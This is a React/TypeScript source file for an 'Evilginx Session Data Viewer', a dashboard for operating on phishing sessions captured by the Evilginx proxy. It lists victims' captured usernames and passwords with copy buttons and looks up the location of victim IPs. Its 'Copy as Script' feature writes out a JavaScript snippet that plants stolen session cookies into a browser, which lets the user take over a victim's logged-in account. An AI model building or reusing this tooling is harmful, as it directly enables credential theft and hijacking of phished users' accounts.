"use client"

import type React from "react"
import { useState, useCallback, useEffect } from "react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Checkbox } from "@/components/ui/checkbox"
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card"
import { ChevronRight, Upload, Download, Trash2 } from "lucide-react"

// ... (Keep the SessionData and GeoInfo interfaces as they are)
interface SessionData {
  id?: string
  session_id?: string
  username?: string
  password?: string
  remote_addr?: string
  phishlet?: string
  landing_url?: string
  useragent?: string
  create_time?: number
  update_time?: number
  tokens?: Record<string, any>
  custom?: Record<string, any>
}

interface GeoInfo {
  country: string
  countryCode: string
  flag: string
}


export default function EvilginxViewer() {
  const [sessions, setSessions] = useState<SessionData[]>([])
  const [filteredSessions, setFilteredSessions] = useState<SessionData[]>([])
  const [geoCache, setGeoCache] = useState<Map<string, GeoInfo>>(new Map())
  const [searchQuery, setSearchQuery] = useState("")
  const [filterCredentials, setFilterCredentials] = useState(false)
  const [filterCookies, setFilterCookies] = useState(false)
  const [expandedSessions, setExpandedSessions] = useState<Set<string>>(new Set())
  const [isLoading, setIsLoading] = useState(false)
  const [isBackendLoading, setIsBackendLoading] = useState(true);


  // ... (Keep the parseRedisData and getCountryFlag functions as they are)
  const parseRedisData = useCallback((content: string): SessionData[] => {
    try {
      const sessions: SessionData[] = []
      const lines = content.split("\n")

      for (let i = 0; i < lines.length; i++) {
        const line = lines[i].trim()

        if (line.includes("sessions:") && i + 1 < lines.length) {
          try {
            let jsonLine = ""
            for (let j = i + 1; j < lines.length && j < i + 10; j++) {
              const nextLine = lines[j].trim()
              if (nextLine.startsWith("{") && nextLine.endsWith("}")) {
                jsonLine = nextLine
                break
              }
            }

            if (jsonLine) {
              const sessionData = JSON.parse(jsonLine)
              sessions.push(sessionData)
            }
          } catch (e) {
            console.warn("Failed to parse session data:", e)
          }
        }
      }

      return sessions
    } catch (error) {
      console.error("Error parsing data:", error)
      return []
    }
  }, [])

  const getCountryFlag = useCallback((countryCode: string): string => {
    if (!countryCode) return "🌍"
    return countryCode.toUpperCase().replace(/./g, (char, i) => String.fromCodePoint(127397 + char.charCodeAt(0)))
  }, [])


  const lookupGeolocations = useCallback(
    async (sessionData: SessionData[]) => {
      const uniqueIPs = [...new Set(sessionData.map((s) => s.remote_addr).filter((ip) => ip))] as string[]
      const newGeoCache = new Map(geoCache)

      for (const ip of uniqueIPs) {
        if (!newGeoCache.has(ip)) {
          try {
            const response = await fetch(`https://ipapi.co/${ip}/json/`)
            const data = await response.json()
            newGeoCache.set(ip, {
              country: data.country_name || "Unknown",
              countryCode: data.country_code || "",
              flag: getCountryFlag(data.country_code),
            })
          } catch (error) {
            newGeoCache.set(ip, { country: "Unknown", countryCode: "", flag: "🌍" })
          }
        }
      }

      setGeoCache(newGeoCache)
    },
    [geoCache, getCountryFlag],
  )
    
  // Fetch initial data from the backend on component mount
  useEffect(() => {
    const fetchSessions = async () => {
      try {
        const response = await fetch('/api/sessions');
        if (!response.ok) throw new Error("Failed to fetch");
        const data = await response.json();
        if (data && data.length > 0) {
          setSessions(data);
          setFilteredSessions(data);
          lookupGeolocations(data);
        }
      } catch (error) {
        console.error('Failed to fetch sessions from backend:', error);
      } finally {
        setIsBackendLoading(false);
      }
    };

    fetchSessions();
  }, [lookupGeolocations]);

  const handleFileLoad = useCallback(
    async (event: React.ChangeEvent<HTMLInputElement>) => {
      const files = Array.from(event.target.files || [])
      if (files.length === 0) return

      setIsLoading(true)
      let allSessions: SessionData[] = []

      for (const file of files) {
        const content = await file.text()
        const sessionData = parseRedisData(content)
        allSessions = allSessions.concat(sessionData)
      }

      setSessions(allSessions)
      setFilteredSessions(allSessions)
      setIsLoading(false)
      
      // ==> NEW: Save the loaded sessions to the backend
      try {
        await fetch('/api/sessions', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(allSessions),
        });
      } catch (error) {
        console.error('Failed to save sessions to backend:', error);
      }

      event.target.value = ""
      lookupGeolocations(allSessions)
    },
    [parseRedisData, lookupGeolocations],
  )
  
  // ==> NEW: Function to clear all session data
  const clearAllSessions = useCallback(async () => {
    if (confirm("Are you sure you want to delete all stored session data? This cannot be undone.")) {
        try {
            await fetch('/api/sessions', { method: 'DELETE' });
            setSessions([]);
            setFilteredSessions([]);
            setGeoCache(new Map());
        } catch (error) {
            console.error('Failed to clear sessions:', error);
        }
    }
  }, []);

  // ... (Keep the applyFilters, copyToClipboard, exportData, and other functions as they are)
  const applyFilters = useCallback(() => {
    const filtered = sessions.filter((session) => {
      // Filter by credentials
      if (filterCredentials && !(session.username && session.password)) {
        return false
      }

      // Filter by cookies/tokens
      if (filterCookies && !(session.tokens && Object.keys(session.tokens).length > 0)) {
        return false
      }

      // Filter by search query
      if (searchQuery) {
        const searchableText = [
          session.username,
          session.password,
          session.remote_addr,
          session.phishlet,
          session.landing_url,
          session.useragent,
          session.session_id,
          session.id,
        ]
          .join(" ")
          .toLowerCase()

        if (!searchableText.includes(searchQuery.toLowerCase())) {
          return false
        }
      }

      return true
    })

    setFilteredSessions(filtered)
  }, [sessions, filterCredentials, filterCookies, searchQuery])

  useEffect(() => {
    applyFilters()
  }, [applyFilters])

  const copyToClipboard = useCallback(async (text: string, buttonId: string) => {
    try {
      await navigator.clipboard.writeText(text)

      // Update button state
      const button = document.getElementById(buttonId)
      if (button) {
        const originalText = button.textContent
        button.textContent = "Copied!"
        button.className = button.className + " bg-green-500"

        setTimeout(() => {
          button.textContent = originalText
          button.className = button.className.replace(" bg-green-500", "")
        }, 2000)
      }
    } catch (err) {
      console.error("Failed to copy text: ", err)
      // Fallback for older browsers
      const textArea = document.createElement("textarea")
      textArea.value = text
      document.body.appendChild(textArea)
      textArea.select()
      document.execCommand("copy")
      document.body.removeChild(textArea)
    }
  }, [])


  const exportData = useCallback(() => {
    const dataStr = JSON.stringify(filteredSessions, null, 2)
    const dataBlob = new Blob([dataStr], { type: "application/json" })
    const url = URL.createObjectURL(dataBlob)
    const link = document.createElement("a")
    link.href = url
    link.download = `evilginx-sessions-${new Date().toISOString().split("T")[0]}.json`
    link.click()
    URL.revokeObjectURL(url)
  }, [filteredSessions])

  const toggleSession = useCallback((sessionId: string) => {
    setExpandedSessions((prev) => {
      const newSet = new Set(prev)
      if (newSet.has(sessionId)) {
        newSet.delete(sessionId)
      } else {
        newSet.add(sessionId)
      }
      return newSet
    })
  }, [])

  const copySingleSessionCookiesAsJson = useCallback(
    (session: SessionData) => {
      // debugger;
      const cookies: any[] = [];
      const expirationDate = 1790266200;

      if (session.tokens && Object.keys(session.tokens).length > 0) {
        Object.entries(session.tokens).forEach(([domainKey, domainTokens]) => {
          if (typeof domainTokens === "object" && domainTokens !== null) {
            Object.entries(domainTokens).forEach(([tokenName, tokenObj]) => {
              const t = tokenObj as {
                Path?: string;
                Value?: string;
                Name?: string;
                HttpOnly?: boolean;
                HostOnly?: boolean;
                Secure?: boolean;
                SameSite?: number | string;
              };
              cookies.push({
                path: t.Path || "/",
                domain: domainKey.startsWith(".") ? domainKey.substring(1) : domainKey,
                expirationDate,
                value: t.Value,
                name: t.Name,
                httpOnly: !!t.HttpOnly,
                hostOnly: !!t.HostOnly,
                secure: !!t.Secure,
                sameSite: t.SameSite === 4 ? "no_restriction" : t.SameSite
              });
            });
          }
        });
      }

      const scriptOutput = `${JSON.stringify(cookies)}`;

      const sessionId = session.id || session.session_id || "session";
      copyToClipboard(scriptOutput, `copy-cookies-json-${sessionId}`);
    },
    [copyToClipboard],
  )

  const copySingleSessionCookiesAsScript = useCallback(
    (session: SessionData) => {
      let script = ""
      const cookies: any[] = [];
      const expirationDate = 1790266200;

      if (session.tokens && Object.keys(session.tokens).length > 0) {
        Object.entries(session.tokens).forEach(([domainKey, domainTokens]) => {
          if (typeof domainTokens === "object" && domainTokens !== null) {
            Object.entries(domainTokens).forEach(([tokenName, tokenObj]) => {
              const t = tokenObj as {
                Path?: string;
                Value?: string;
                Name?: string;
                HttpOnly?: boolean;
                HostOnly?: boolean;
                Secure?: boolean;
                SameSite?: number | string;
              };
              cookies.push({
                path: t.Path || "/",
                domain: domainKey.startsWith(".") ? domainKey.substring(1) : domainKey,
                expirationDate,
                value: t.Value,
                name: t.Name,
                httpOnly: !!t.HttpOnly,
                hostOnly: !!t.HostOnly,
                secure: !!t.Secure,
                sameSite: t.SameSite === 4 ? "no_restriction" : t.SameSite
              });
            });
          }
        });
      }
      script = "(() => {let cookies = " + JSON.stringify(cookies) + "; function setCookie(key, value, domain, expires, path, isSecure = null) { domain = domain ? domain : window.location.hostname; if (key.startsWith('__Host')) { console.log('!important not set domain or browser will rejected due to setting a domain=>', key, value); document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`; } else if (key.startsWith('__Secure')) { console.log('!important set secure flag or browser will rejected due to missing Secure directive=>', key, value); document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`; } else { if (isSecure) { if (window.location.hostname == domain) { document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`; } else { document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`; } } else { console.log('Standard cookies Set', key, value); if (window.location.hostname == domain) { document.cookie = `${key}=${value};${expires};path=${path}`; } else { document.cookie = `${key}=${value};${expires};domain=${domain};path=${path}`; } } } } for (let cookie of cookies) { setCookie(cookie.name, cookie.value, cookie.domain, cookie.expires, cookie.path, cookie.secure); }})()";
      const sessionId = session.id || session.session_id || "session"
      copyToClipboard(script, `copy-cookies-script-${sessionId}`)
    },
    [copyToClipboard],
  )


  const stats = {
    total: sessions.length,
    withCredentials: sessions.filter((s) => s.username && s.password).length,
    uniqueIPs: new Set(sessions.map((s) => s.remote_addr)).size,
    uniquePhishlets: new Set(sessions.map((s) => s.phishlet)).size,
  }

  return (
    <div className="min-h-screen bg-gray-50 p-4">
      <div className="max-w-7xl mx-auto space-y-6">
        {/* Header */}
        <Card>
          <CardHeader>
            <CardTitle className="text-2xl font-bold text-gray-900">Evilginx Session Data Viewer</CardTitle>
            <p className="text-gray-600">
              Analyze captured phishing session data with advanced filtering and export capabilities
            </p>
          </CardHeader>
        </Card>

        {/* Controls */}
        <Card>
          <CardContent className="p-6">
            <div className="flex flex-wrap gap-4 items-center">
              <div className="relative">
                <input
                  type="file"
                  id="fileInput"
                  className="absolute inset-0 w-full h-full opacity-0 cursor-pointer"
                  accept=".txt,.redis,.dump"
                  multiple
                  onChange={handleFileLoad}
                />
                <Button className="flex items-center gap-2">
                  <Upload className="w-4 h-4" />
                  Load Session Data
                </Button>
              </div>

              <div className="flex items-center gap-4">
                <div className="flex items-center space-x-2">
                  <Checkbox id="credentials" checked={filterCredentials} onCheckedChange={()=>setFilterCredentials} />
                  <label htmlFor="credentials" className="text-sm font-medium">
                    Only with Credentials
                  </label>
                </div>

                <div className="flex items-center space-x-2">
                  <Checkbox id="cookies" checked={filterCookies} onCheckedChange={()=>setFilterCookies} />
                  <label htmlFor="cookies" className="text-sm font-medium">
                    Only with Cookies/Tokens
                  </label>
                </div>
              </div>

              <Input
                placeholder="Search sessions by username, IP, phishlet, or any field..."
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                className="flex-1 min-w-[300px]"
              />

              <Button
                onClick={exportData}
                disabled={filteredSessions.length === 0}
                variant="outline"
                className="flex items-center gap-2 bg-transparent"
              >
                <Download className="w-4 h-4" />
                Export Filtered
              </Button>
              
              {/* ==> NEW: Clear All Data Button */}
              <Button
                onClick={clearAllSessions}
                disabled={sessions.length === 0}
                variant="destructive"
                className="flex items-center gap-2"
              >
                <Trash2 className="w-4 h-4" />
                Clear All Data
              </Button>

            </div>
          </CardContent>
        </Card>

        {/* Stats and Sessions sections remain the same, but with new loading indicator */}

        {/* ... (Stats section code is unchanged) ... */}
        <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
          <Card>
            <CardContent className="p-6">
              <div className="text-3xl font-bold text-gray-900">{stats.total}</div>
              <div className="text-sm text-gray-600">Total Sessions</div>
            </CardContent>
          </Card>
          <Card
            className={`cursor-pointer transition-colors ${filterCredentials ? "bg-red-50 border-red-200" : "hover:bg-gray-50"}`}
            onClick={() => setFilterCredentials(!filterCredentials)}
          >
            <CardContent className="p-6">
              <div className={`text-3xl font-bold ${filterCredentials ? "text-red-700" : "text-red-600"}`}>
                {stats.withCredentials}
              </div>
              <div className={`text-sm ${filterCredentials ? "text-red-700" : "text-gray-600"}`}>
                With Credentials {filterCredentials && "(Active Filter)"}
              </div>
            </CardContent>
          </Card>
          <Card>
            <CardContent className="p-6">
              <div className="text-3xl font-bold text-gray-900">{stats.uniqueIPs}</div>
              <div className="text-sm text-gray-600">Unique IPs</div>
            </CardContent>
          </Card>
          <Card>
            <CardContent className="p-6">
              <div className="text-3xl font-bold text-gray-900">{stats.uniquePhishlets}</div>
              <div className="text-sm text-gray-600">Phishlets Used</div>
            </CardContent>
          </Card>
        </div>


        <Card>
          <CardContent className="p-0">
            {/* ==> UPDATED: Loading Indicators */}
            {isBackendLoading ? (
              <div className="p-12 text-center text-gray-600">Loading stored sessions...</div>
            ) : isLoading ? (
              <div className="p-12 text-center text-gray-600">Loading and parsing files...</div>
            ) : filteredSessions.length === 0 ? (
              <div className="p-12 text-center text-gray-600">
                <h3 className="text-lg font-semibold mb-2">
                  {sessions.length === 0 ? "No Data Loaded" : "No Sessions Found"}
                </h3>
                <p>
                  {sessions.length === 0
                    ? "Please load a session data file to begin analysis"
                    : "Try adjusting your search criteria or filters"}
                </p>
              </div>
            ) : (
                // ... (The rest of your JSX for displaying sessions is unchanged)
                <div className="divide-y divide-gray-200">
                {filteredSessions.map((session, index) => {
                  const sessionId = session.id || session.session_id || `session-${index}`
                  const isExpanded = expandedSessions.has(sessionId)
                  const hasCredentials = session.username && session.password
                  const geoInfo = geoCache.get(session.remote_addr || "")

                  return (
                    <div key={sessionId} className="hover:bg-gray-50">
                      <div
                        className="p-6 cursor-pointer flex items-center gap-4"
                        onClick={() => toggleSession(sessionId)}
                      >
                        <div className={`w-3 h-3 rounded-full ${hasCredentials ? "bg-red-500" : "bg-gray-400"}`} />

                        <div className="flex-1 grid grid-cols-1 md:grid-cols-5 gap-4">
                          <div>
                            <div className="text-xs text-gray-500 uppercase tracking-wide">Session ID</div>
                            <div className="font-medium text-sm">{sessionId}</div>
                          </div>
                          <div>
                            <div className="text-xs text-gray-500 uppercase tracking-wide">Phishlet</div>
                            <div className="font-medium text-sm">{session.phishlet || "N/A"}</div>
                          </div>
                          <div>
                            <div className="text-xs text-gray-500 uppercase tracking-wide">Credentials</div>
                            <div className={`font-medium text-sm ${hasCredentials ? "text-red-600" : ""}`}>
                              {hasCredentials ? `${session.username}:${session.password}` : "None captured"}
                            </div>
                          </div>
                          <div>
                            <div className="text-xs text-gray-500 uppercase tracking-wide">IP Address</div>
                            <div className="font-medium text-sm">
                              {geoInfo && <span className="mr-2">{geoInfo.flag}</span>}
                              {session.remote_addr || "N/A"}
                              {geoInfo && geoInfo.country !== "Unknown" && (
                                <span className="text-gray-500"> ({geoInfo.country})</span>
                              )}
                            </div>
                          </div>
                          <div>
                            <div className="text-xs text-gray-500 uppercase tracking-wide">Created</div>
                            <div className="font-medium text-sm">
                              {session.create_time ? new Date(session.create_time * 1000).toLocaleString() : "N/A"}
                            </div>
                          </div>
                        </div>

                        <ChevronRight
                          className={`w-5 h-5 text-gray-400 transition-transform ${isExpanded ? "rotate-90" : ""}`}
                        />
                      </div>

                      {isExpanded && (
                        <div className="px-6 pb-6 bg-gray-50 border-t border-gray-200">
                          <div className="grid grid-cols-1 lg:grid-cols-2 xl:grid-cols-3 gap-6 mt-6">
                            {/* Session Information */}
                            <Card>
                              <CardHeader>
                                <CardTitle className="text-base">Session Information</CardTitle>
                              </CardHeader>
                              <CardContent className="space-y-2">
                                <div className="text-sm">
                                  <strong>Session ID:</strong> {session.session_id || "N/A"}
                                </div>
                                <div className="text-sm">
                                  <strong>Landing URL:</strong> {session.landing_url || "N/A"}
                                </div>
                                <div className="text-sm">
                                  <strong>Created:</strong>{" "}
                                  {session.create_time ? new Date(session.create_time * 1000).toLocaleString() : "N/A"}
                                </div>
                                <div className="text-sm">
                                  <strong>Updated:</strong>{" "}
                                  {session.update_time ? new Date(session.update_time * 1000).toLocaleString() : "N/A"}
                                </div>
                              </CardContent>
                            </Card>

                            {/* Client Information */}
                            <Card>
                              <CardHeader>
                                <CardTitle className="text-base">Client Information</CardTitle>
                              </CardHeader>
                              <CardContent className="space-y-2">
                                <div className="text-sm">
                                  <strong>IP Address:</strong> {session.remote_addr || "N/A"}
                                  {geoInfo && geoInfo.country !== "Unknown" && (
                                    <span className="text-gray-500"> ({geoInfo.country})</span>
                                  )}
                                </div>
                                <div className="text-sm">
                                  <strong>User Agent:</strong> {session.useragent || "N/A"}
                                </div>
                              </CardContent>
                            </Card>

                            {/* Credentials */}
                            {hasCredentials && (
                              <Card>
                                <CardHeader>
                                  <CardTitle className="text-base">Captured Credentials</CardTitle>
                                </CardHeader>
                                <CardContent className="space-y-2">
                                  <div className="flex items-center justify-between">
                                    <div className="text-sm">
                                      <strong>Username:</strong>
                                      <span className="text-red-600 ml-2">{session.username}</span>
                                    </div>
                                    <Button
                                      id={`copy-username-${sessionId}`}
                                      size="sm"
                                      variant="outline"
                                      onClick={(e) => {
                                        e.stopPropagation()
                                        copyToClipboard(session.username || "", `copy-username-${sessionId}`)
                                      }}
                                    >
                                      Copy
                                    </Button>
                                  </div>
                                  <div className="flex items-center justify-between">
                                    <div className="text-sm">
                                      <strong>Password:</strong>
                                      <span className="text-red-600 ml-2">{session.password}</span>
                                    </div>
                                    <Button
                                      id={`copy-password-${sessionId}`}
                                      size="sm"
                                      variant="outline"
                                      onClick={(e) => {
                                        e.stopPropagation()
                                        copyToClipboard(session.password || "", `copy-password-${sessionId}`)
                                      }}
                                    >
                                      Copy
                                    </Button>
                                  </div>
                                </CardContent>
                              </Card>
                            )}

                            {/* Tokens */}
                            {session.tokens && Object.keys(session.tokens).length > 0 && (
                              <Card className="lg:col-span-2 xl:col-span-3">
                                <CardHeader>
                                  <div className="flex items-center justify-between">
                                    <CardTitle className="text-base">Captured Tokens</CardTitle>
                                    <div className="flex gap-2">
                                      <Button
                                        id={`copy-cookies-json-${sessionId}`}
                                        size="sm"
                                        variant="outline"
                                        onClick={(e) => {
                                          e.stopPropagation()
                                          copySingleSessionCookiesAsJson(session)
                                          console.log(JSON.stringify(session))
                                          // debugger;
                                        }}
                                      >
                                        Copy as JSON
                                      </Button>
                                      <Button
                                        id={`copy-cookies-script-${sessionId}`}
                                        size="sm"
                                        variant="outline"
                                        onClick={(e) => {
                                          e.stopPropagation()
                                          copySingleSessionCookiesAsScript(session)
                                          console.log(JSON.stringify(session))
                                          // debugger
                                        }}
                                      >
                                        Copy as Script
                                      </Button>
                                    </div>
                                  </div>
                                </CardHeader>
                                <CardContent className="space-y-3">
                                  {Object.entries(session.tokens).map(([key, value]) => {
                                    const tokenValue =
                                      typeof value === "object" ? JSON.stringify(value, null, 2) : String(value)
                                    const tokenId = `token-${sessionId}-${key}`

                                    return (
                                      <div key={key} className="bg-yellow-50 border border-yellow-200 rounded p-3">
                                        <div className="flex items-center justify-between mb-2">
                                          <strong className="text-sm">{key}:</strong>
                                          <Button
                                            id={`copy-${tokenId}`}
                                            size="sm"
                                            variant="outline"
                                            onClick={(e) => {
                                              e.stopPropagation()
                                              copyToClipboard(tokenValue, `copy-${tokenId}`)
                                            }}
                                          >
                                            Copy
                                          </Button>
                                        </div>
                                        <pre className="text-xs font-mono bg-white p-2 rounded border overflow-x-auto">
                                          {tokenValue}
                                        </pre>
                                      </div>
                                    )
                                  })}
                                </CardContent>
                              </Card>
                            )}

                            {/* Custom Data */}
                            {session.custom && Object.keys(session.custom).length > 0 && (
                              <Card className="lg:col-span-2 xl:col-span-3">
                                <CardHeader>
                                  <CardTitle className="text-base">Custom Data</CardTitle>
                                </CardHeader>
                                <CardContent>
                                  <pre className="text-xs font-mono bg-gray-100 p-3 rounded overflow-x-auto">
                                    {JSON.stringify(session.custom, null, 2)}
                                  </pre>
                                </CardContent>
                              </Card>
                            )}
                          </div>
                        </div>
                      )}
                    </div>
                  )
                })}
              </div>
            )}
          </CardContent>
        </Card>
      </div>
    </div>
  )
}